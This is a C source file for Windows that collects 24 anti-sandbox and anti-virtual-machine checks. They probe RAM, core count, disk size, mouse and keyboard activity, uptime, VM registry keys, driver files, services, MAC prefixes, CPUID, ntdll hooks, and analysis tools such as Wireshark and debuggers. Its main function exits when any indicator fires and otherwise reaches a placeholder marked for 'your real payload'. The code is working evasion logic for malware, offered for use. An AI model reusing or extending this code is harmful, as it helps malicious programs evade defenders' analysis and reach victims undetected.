/**
 *
 * A collection of anti‑sandbox / anti‑VM detection functions.
 * Each function returns 1 if an indicator is found, otherwise 0.
 *
 * Compile (MSVC): cl sandbox_detection.c /Fe:detector.exe
 * Compile (MinGW): gcc sandbox_detection.c -o detector.exe -liphlpapi -lws2_32
 */
#include <winsock2.h>
#include <windows.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <iphlpapi.h>
#include <winsock2.h>
#include <tlhelp32.h>
#include <intrin.h>      // for __cpuid
#include <winreg.h>
#include <shlobj.h>       // for SHGetFolderPath
#include <time.h>

#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "ws2_32.lib")

// ------------------------------------------------------------------
// 1. RAM size – less than 4GB often indicates a sandbox
// ------------------------------------------------------------------
int check_ram_size() {
    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    GlobalMemoryStatusEx(&mem);
    // Return 1 if total physical RAM < 4 GB
    return (mem.ullTotalPhys < 4ULL * 1024 * 1024 * 1024);
}

// ------------------------------------------------------------------
// 2. CPU core count – 1 or 2 cores is common in cheap VMs
// ------------------------------------------------------------------
int check_cpu_cores() {
    SYSTEM_INFO sysInfo;
    GetSystemInfo(&sysInfo);
    return (sysInfo.dwNumberOfProcessors <= 2);
}

// ------------------------------------------------------------------
// 3. Disk size – system drive smaller than 60 GB is suspicious
// ------------------------------------------------------------------
int check_disk_size() {
    ULARGE_INTEGER freeBytesAvailable, totalNumberOfBytes, totalNumberOfFreeBytes;
    if (GetDiskFreeSpaceExA("C:\\", &freeBytesAvailable, &totalNumberOfBytes, &totalNumberOfFreeBytes)) {
        // totalNumberOfBytes.QuadPart is total drive size in bytes
        return (totalNumberOfBytes.QuadPart < 60ULL * 1024 * 1024 * 1024);
    }
    return 0; // if we can't check, assume it's normal
}

// ------------------------------------------------------------------
// 4. Screen resolution – many sandboxes use low res (800x600, 1024x768)
// ------------------------------------------------------------------
int check_screen_resolution() {
    int width  = GetSystemMetrics(SM_CXSCREEN);
    int height = GetSystemMetrics(SM_CYSCREEN);
    return (width < 1024 || height < 768);
}

// ------------------------------------------------------------------
// 5. Mouse movement – no movement over 5 seconds => sandbox
// ------------------------------------------------------------------
int check_mouse_movement() {
    POINT p1, p2;
    if (!GetCursorPos(&p1)) return 0;   // can't get cursor? assume normal
    Sleep(5000);   // wait 5 seconds
    if (!GetCursorPos(&p2)) return 0;
    return (p1.x == p2.x && p1.y == p2.y);
}

// ------------------------------------------------------------------
// 6. System uptime – less than 10 minutes suggests fresh sandbox
// ------------------------------------------------------------------
int check_system_uptime() {
    ULONGLONG uptime_ms = GetTickCount64();
    ULONGLONG uptime_sec = uptime_ms / 1000;
    return (uptime_sec < 10 * 60);   // less than 10 minutes
}

// ------------------------------------------------------------------
// 7. Last user input – idle time > 10 minutes indicates no user
// ------------------------------------------------------------------
int check_user_idle() {
    LASTINPUTINFO lii;
    lii.cbSize = sizeof(LASTINPUTINFO);
    if (!GetLastInputInfo(&lii)) return 0;
    DWORD idle_ms = GetTickCount() - lii.dwTime;
    return (idle_ms > 10 * 60 * 1000);   // idle longer than 10 minutes
}

// ------------------------------------------------------------------
// 8. Time acceleration – sleep 3 seconds, measure real elapsed time
// ------------------------------------------------------------------
int check_time_acceleration() {
    time_t start = time(NULL);
    Sleep(3000);      // request 3 seconds
    time_t end = time(NULL);
    time_t elapsed = end - start;
    // If elapsed is less than 2 or more than 4 seconds, sandbox is likely manipulating time
    return (elapsed < 2 || elapsed > 4);
}

// ------------------------------------------------------------------
// 9. Registry keys – VMware, VirtualBox, etc.
// ------------------------------------------------------------------
int check_vm_registry() {
    HKEY hKey;
    // Common VMware keys
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\VMware, Inc.\\VMware Tools", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return 1;
    }
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DEVICEMAP\\Scsi\\Scsi Port 0\\Scsi Bus 0\\Target Id 0\\Logical Unit Id 0", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char buffer[256];
        DWORD size = sizeof(buffer);
        if (RegQueryValueExA(hKey, "Identifier", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
            if (strstr(buffer, "VMWARE") || strstr(buffer, "VBOX")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        RegCloseKey(hKey);
    }
    // VirtualBox
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Oracle\\VirtualBox Guest Additions", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return 1;
    }
    // QEMU / Xen often appear in BIOS strings (checked separately)
    return 0;
}

// ------------------------------------------------------------------
// 10. VM-specific files
// ------------------------------------------------------------------
int check_vm_files() {
    const char* files[] = {
        "C:\\Windows\\System32\\drivers\\VBoxMouse.sys",
        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys",
        "C:\\Windows\\System32\\drivers\\VBoxSF.sys",
        "C:\\Windows\\System32\\drivers\\VBoxVideo.sys",
        "C:\\Windows\\System32\\vboxdisp.dll",
        "C:\\Windows\\System32\\vboxhook.dll",
        "C:\\Windows\\System32\\vboxmrxnp.dll",
        "C:\\Windows\\System32\\vboxogl.dll",
        "C:\\Windows\\System32\\vboxoglarrayspu.dll",
        "C:\\Windows\\System32\\vboxoglcrutil.dll",
        "C:\\Windows\\System32\\vboxoglerrorspu.dll",
        "C:\\Windows\\System32\\vboxoglfeedbackspu.dll",
        "C:\\Windows\\System32\\vboxoglpackspu.dll",
        "C:\\Windows\\System32\\vboxoglpassthroughspu.dll",
        "C:\\Windows\\System32\\VBoxControl.exe",
        "C:\\Windows\\System32\\VBoxService.exe",
        "C:\\Windows\\System32\\VBoxTray.exe",
        "C:\\Windows\\System32\\drivers\\vmmouse.sys",
        "C:\\Windows\\System32\\drivers\\vm3dgl.dll",
        "C:\\Windows\\System32\\drivers\\vmdum.dll",
        "C:\\Windows\\System32\\vm3dgl.dll",
        "C:\\Windows\\System32\\vmtray.dll",
        "C:\\Windows\\System32\\vmGuestLib.dll"
    };
    for (int i = 0; i < sizeof(files)/sizeof(files[0]); i++) {
        if (GetFileAttributesA(files[i]) != INVALID_FILE_ATTRIBUTES)
            return 1;
    }
    return 0;
}

// ------------------------------------------------------------------
// 11. VM processes
// ------------------------------------------------------------------
int check_vm_processes() {
    const char* procs[] = {
        "vmtoolsd.exe",
        "vmwaretray.exe",
        "vmwareuser.exe",
        "VBoxService.exe",
        "VBoxTray.exe",
        "xenservice.exe"
    };
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (Process32First(snapshot, &pe)) {
        do {
            for (int i = 0; i < sizeof(procs)/sizeof(procs[0]); i++) {
                if (_stricmp(pe.szExeFile, procs[i]) == 0) {
                    CloseHandle(snapshot);
                    return 1;
                }
            }
        } while (Process32Next(snapshot, &pe));
    }
    CloseHandle(snapshot);
    return 0;
}

// ------------------------------------------------------------------
// 12. VM services (quick check – just try to open the service)
// ------------------------------------------------------------------
int check_vm_services() {
    SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    const char* services[] = { "VMTools", "VBoxService", "xensvc" };
    for (int i = 0; i < sizeof(services)/sizeof(services[0]); i++) {
        SC_HANDLE svc = OpenServiceA(scm, services[i], SERVICE_QUERY_STATUS);
        if (svc) {
            CloseServiceHandle(svc);
            CloseServiceHandle(scm);
            return 1;
        }
    }
    CloseServiceHandle(scm);
    return 0;
}

// ------------------------------------------------------------------
// 13. BIOS strings – manufacturer or product containing VM indicators
// ------------------------------------------------------------------
int check_bios_strings() {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System\\BIOS", 0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char buffer[256];
        DWORD size = sizeof(buffer);
        if (RegQueryValueExA(hKey, "SystemManufacturer", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
            if (strstr(buffer, "VMware") || strstr(buffer, "VirtualBox") || strstr(buffer, "Xen") || strstr(buffer, "QEMU") || strstr(buffer, "innotek")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        size = sizeof(buffer);
        if (RegQueryValueExA(hKey, "SystemProductName", NULL, NULL, (LPBYTE)buffer, &size) == ERROR_SUCCESS) {
            if (strstr(buffer, "VMware") || strstr(buffer, "VirtualBox") || strstr(buffer, "Xen") || strstr(buffer, "QEMU") || strstr(buffer, "innotek")) {
                RegCloseKey(hKey);
                return 1;
            }
        }
        RegCloseKey(hKey);
    }
    return 0;
}

// ------------------------------------------------------------------
// 14. MAC address – known OUI prefixes for VMs
// ------------------------------------------------------------------
static const char* vm_mac_prefixes[] = {
    "00-05-69", // VMware
    "00-0C-29", // VMware
    "00-1C-14", // VMware
    "00-50-56", // VMware
    "00-1C-42", // Parallels
    "00-03-FF", // Microsoft Hyper-V
    "00-0F-4B", // Virtual Iron
    "00-16-3E", // Xen
    "08-00-27", // VirtualBox
    "00-15-5D"  // Hyper-V
};


int check_mac_address() {
    ULONG bufSize = 0;
    DWORD dwRet;

    // First call to get required buffer size
    dwRet = GetAdaptersAddresses(AF_UNSPEC, 0, NULL, NULL, &bufSize);
    if (dwRet == ERROR_BUFFER_OVERFLOW || dwRet == ERROR_SUCCESS) {
        // Allocate memory for the adapter addresses
        PIP_ADAPTER_ADDRESSES pAddresses = (IP_ADAPTER_ADDRESSES*)malloc(bufSize);
        if (!pAddresses) return 0;

        dwRet = GetAdaptersAddresses(AF_UNSPEC, 0, NULL, pAddresses, &bufSize);
        if (dwRet == ERROR_SUCCESS) {
            PIP_ADAPTER_ADDRESSES pCurr = pAddresses;
            while (pCurr) {
                if (pCurr->PhysicalAddressLength == 6) {
                    char mac_prefix[9];
                    snprintf(mac_prefix, sizeof(mac_prefix), "%02X-%02X-%02X",
                             pCurr->PhysicalAddress[0],
                             pCurr->PhysicalAddress[1],
                             pCurr->PhysicalAddress[2]);
                    for (int i = 0; i < sizeof(vm_mac_prefixes)/sizeof(vm_mac_prefixes[0]); i++) {
                        if (strcmp(mac_prefix, vm_mac_prefixes[i]) == 0) {
                            free(pAddresses);
                            return 1;
                        }
                    }
                }
                pCurr = pCurr->Next;
            }
        }
        free(pAddresses);
    } else {
        // Fallback for older systems: use GetAdaptersInfo
        ULONG infoSize = 0;
        GetAdaptersInfo(NULL, &infoSize);
        PIP_ADAPTER_INFO pInfo = (IP_ADAPTER_INFO*)malloc(infoSize);
        if (pInfo) {
            if (GetAdaptersInfo(pInfo, &infoSize) == NO_ERROR) {
                PIP_ADAPTER_INFO pCurr = pInfo;
                while (pCurr) {
                    if (pCurr->AddressLength == 6) {
                        char mac_prefix[9];
                        snprintf(mac_prefix, sizeof(mac_prefix), "%02X-%02X-%02X",
                                 pCurr->Address[0], pCurr->Address[1], pCurr->Address[2]);
                        for (int i = 0; i < sizeof(vm_mac_prefixes)/sizeof(vm_mac_prefixes[0]); i++) {
                            if (strcmp(mac_prefix, vm_mac_prefixes[i]) == 0) {
                                free(pInfo);
                                return 1;
                            }
                        }
                    }
                    pCurr = pCurr->Next;
                }
            }
            free(pInfo);
        }
    }
    return 0;
}

// ------------------------------------------------------------------
// 15. Hypervisor presence via CPUID
// ------------------------------------------------------------------
int check_hypervisor_cpuid() {
    int cpuInfo[4];
    __cpuid(cpuInfo, 1);
    // Check bit 31 of ECX (hypervisor present)
    return (cpuInfo[2] >> 31) & 1;
}

// ------------------------------------------------------------------
// 16. Debugging ports – common sandbox listeners
// ------------------------------------------------------------------
int check_debug_ports() {
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2,2), &wsa) != 0) return 0;
    SOCKET sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (sock == INVALID_SOCKET) {
        WSACleanup();
        return 0;
    }
    struct sockaddr_in addr;
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = inet_addr("127.0.0.1");
    // Ports often used by sandbox listeners: 1016, 5002, 8000, etc.
    int ports[] = { 1016, 5002, 8000, 1337, 4444, 5555 };
    int detected = 0;
    for (int i = 0; i < sizeof(ports)/sizeof(ports[0]); i++) {
        addr.sin_port = htons(ports[i]);
        if (connect(sock, (struct sockaddr*)&addr, sizeof(addr)) == 0) {
            detected = 1;
            break;
        }
    }
    closesocket(sock);
    WSACleanup();
    return detected;
}

// ------------------------------------------------------------------
// 17. Sandbox artifacts – known directories/files from analysis tools
// ------------------------------------------------------------------
int check_sandbox_artifacts() {
    const char* paths[] = {
        "C:\\agent\\agent.pyw",
        "C:\\analysis",
        "C:\\sandbox",
        "C:\\Tools\\Wireshark",
        "C:\\iDEFENSE",
        "C:\\analysis_logs",
        "C:\\sandbox logs",
        "C:\\Program Files\\Wireshark",
        "C:\\Program Files\\Fiddler",
        "C:\\Program Files\\Procmon",
        "C:\\Program Files\\Process Monitor"
    };
    for (int i = 0; i < sizeof(paths)/sizeof(paths[0]); i++) {
        if (GetFileAttributesA(paths[i]) != INVALID_FILE_ATTRIBUTES)
            return 1;
    }
    return 0;
}

// ------------------------------------------------------------------
// 18. Hostname – often contains "sandbox", "vm", etc.
// ------------------------------------------------------------------
int check_hostname() {
    char host[256];
    if (gethostname(host, sizeof(host)) != 0) return 0;
    // Convert to lower case for comparison
    for (int i = 0; host[i]; i++) host[i] = tolower(host[i]);
    const char* suspicious[] = {
        "sandbox", "virus", "malware", "cuckoo", "analysis", "lab",
        "maltest", "test", "vm-", "pc-", "john-pc", "sample"
    };
    for (int i = 0; i < sizeof(suspicious)/sizeof(suspicious[0]); i++) {
        if (strstr(host, suspicious[i]))
            return 1;
    }
    return 0;
}

// ------------------------------------------------------------------
// 19. Recent files – if very few .lnk files, probably a fresh sandbox
// ------------------------------------------------------------------
int check_recent_files() {
    char recentPath[MAX_PATH];
    if (SHGetFolderPathA(NULL, CSIDL_RECENT, NULL, 0, recentPath) != S_OK)
        return 0;
    char search[MAX_PATH];
    snprintf(search, sizeof(search), "%s\\*.lnk", recentPath);
    WIN32_FIND_DATAA ffd;
    HANDLE hFind = FindFirstFileA(search, &ffd);
    if (hFind == INVALID_HANDLE_VALUE)
        return 1;   // no recent files at all
    int count = 0;
    do {
        count++;
        if (count >= 5) {
            FindClose(hFind);
            return 0;   // enough recent files
        }
    } while (FindNextFileA(hFind, &ffd));
    FindClose(hFind);
    return 1;   // less than 5 recent files
}

// ------------------------------------------------------------------
// 20. Keyboard activity – check if any key was pressed in last 3 sec
// ------------------------------------------------------------------
int check_keyboard_used() {
    // Sample for 3 seconds
    for (int i = 0; i < 300; i++) {   // 300 * 10ms = 3 sec
        for (int key = 0; key < 256; key++) {
            if (GetAsyncKeyState(key) & 0x8000) {
                return 0;   // key pressed, human present
            }
        }
        Sleep(10);
    }
    return 1;   // no key pressed during 3 seconds
}

// ------------------------------------------------------------------
// 21. API hooking detection – check first bytes of NtCreateFile
// ------------------------------------------------------------------
int check_api_hooking() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return 0;
    FARPROC pFunc = GetProcAddress(hNtdll, "NtCreateFile");
    if (!pFunc) return 0;
    unsigned char* bytes = (unsigned char*)pFunc;
    // Common hook opcodes: 0xE9 (jmp rel), 0xFF 0x25 (jmp [addr])
    if (bytes[0] == 0xE9) return 1;
    if (bytes[0] == 0xFF && bytes[1] == 0x25) return 1;
    // Also check for hot-patch: mov edi, edi (0x8B 0xFF) followed by jmp
    if (bytes[0] == 0x8B && bytes[1] == 0xFF && bytes[2] == 0xE9) return 1;
    return 0;
}

// ------------------------------------------------------------------
// 22. Memory write-watch detection – sandboxes may monitor memory
// ------------------------------------------------------------------
int check_memory_watch() {
    // Allocate a page with write-watch
    LPVOID pMem = VirtualAlloc(NULL, 4096, MEM_COMMIT | MEM_WRITE_WATCH, PAGE_READWRITE);
    if (!pMem) return 0;
    // Write to the page (should trigger our own write)
    memset(pMem, 0x41, 100);
    PVOID pages[2] = {0};
    ULONG_PTR count = 0;
    ULONG granularity = 0;
    // Reset and get the list of written pages
    if (GetWriteWatch(WRITE_WATCH_FLAG_RESET, pMem, 4096, pages, &count, &granularity) == 0) {
        // If count > 1, some other page was written unexpectedly (possible monitoring)
        if (count > 1) {
            VirtualFree(pMem, 0, MEM_RELEASE);
            return 1;
        }
    }
    VirtualFree(pMem, 0, MEM_RELEASE);
    return 0;
}

// ------------------------------------------------------------------
// 23. CPUID vendor string – check for known hypervisor vendors
// ------------------------------------------------------------------
int check_cpuid_vendor() {
    int cpuInfo[4];
    char vendor[13];
    __cpuid(cpuInfo, 0);
    memcpy(vendor, &cpuInfo[1], 4);
    memcpy(vendor+4, &cpuInfo[3], 4);
    memcpy(vendor+8, &cpuInfo[2], 4);
    vendor[12] = 0;
    if (strstr(vendor, "KVM") || strstr(vendor, "VMware") || strstr(vendor, "VBoxVBox") || strstr(vendor, "Xen") || strstr(vendor, "Microsoft") || strstr(vendor, "QEMU"))
        return 1;
    return 0;
}

// ------------------------------------------------------------------
// 24. Analysis tools processes
// ------------------------------------------------------------------
int check_analysis_tools() {
    const char* tools[] = {
        "procmon.exe",
        "wireshark.exe",
        "ollydbg.exe",
        "x64dbg.exe",
        "ida.exe",
        "immunitydebugger.exe",
        "windbg.exe",
        "processhacker.exe",
        "tcpview.exe",
        "autoruns.exe",
        "regmon.exe",
        "filemon.exe",
        "dumpcap.exe"
    };
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);
    if (Process32First(snapshot, &pe)) {
        do {
            for (int i = 0; i < sizeof(tools)/sizeof(tools[0]); i++) {
                if (_stricmp(pe.szExeFile, tools[i]) == 0) {
                    CloseHandle(snapshot);
                    return 1;
                }
            }
        } while (Process32Next(snapshot, &pe));
    }
    CloseHandle(snapshot);
    return 0;
}

// ------------------------------------------------------------------
// Example main that runs all checks and exits if any triggers
// ------------------------------------------------------------------
int main() {
    int sandbox_score = 0;
    int total_checks = 0;

    // List all checks (you can comment out any you don't want)
    int (*checks[])() = {
        check_ram_size,
        check_cpu_cores,
        check_disk_size,
        check_screen_resolution,
        check_mouse_movement,
        check_system_uptime,
        check_user_idle,
        check_time_acceleration,
        check_vm_registry,
        check_vm_files,
        check_vm_processes,
        check_vm_services,
        check_bios_strings,
        check_mac_address,
        check_hypervisor_cpuid,
        check_debug_ports,
        check_sandbox_artifacts,
        check_hostname,
        check_recent_files,
        check_keyboard_used,
        check_api_hooking,
        check_memory_watch,
        check_cpuid_vendor,
        check_analysis_tools
    };
    int num_checks = sizeof(checks)/sizeof(checks[0]);

    printf("[*] Running %d anti‑sandbox checks...\n", num_checks);
    for (int i = 0; i < num_checks; i++) {
        if (checks[i]()) {
            sandbox_score++;
            printf("  [!] Check #%d triggered\n", i+1);
        } else {
            printf("  [.] Check #%d passed\n", i+1);
        }
        Sleep(50); // slight delay to avoid patterns
    }

    printf("\n[+] Sandbox score: %d/%d\n", sandbox_score, num_checks);
    if (sandbox_score > 0) {
        printf("[!] Sandbox environment detected ; exiting.\n");
        exit(1);
    } else {
        printf("[✓] No sandbox indicators found ; continuing.\n");
    }

    // Your real payload would go here
    printf("Running actual program...\n");
    return 0;
}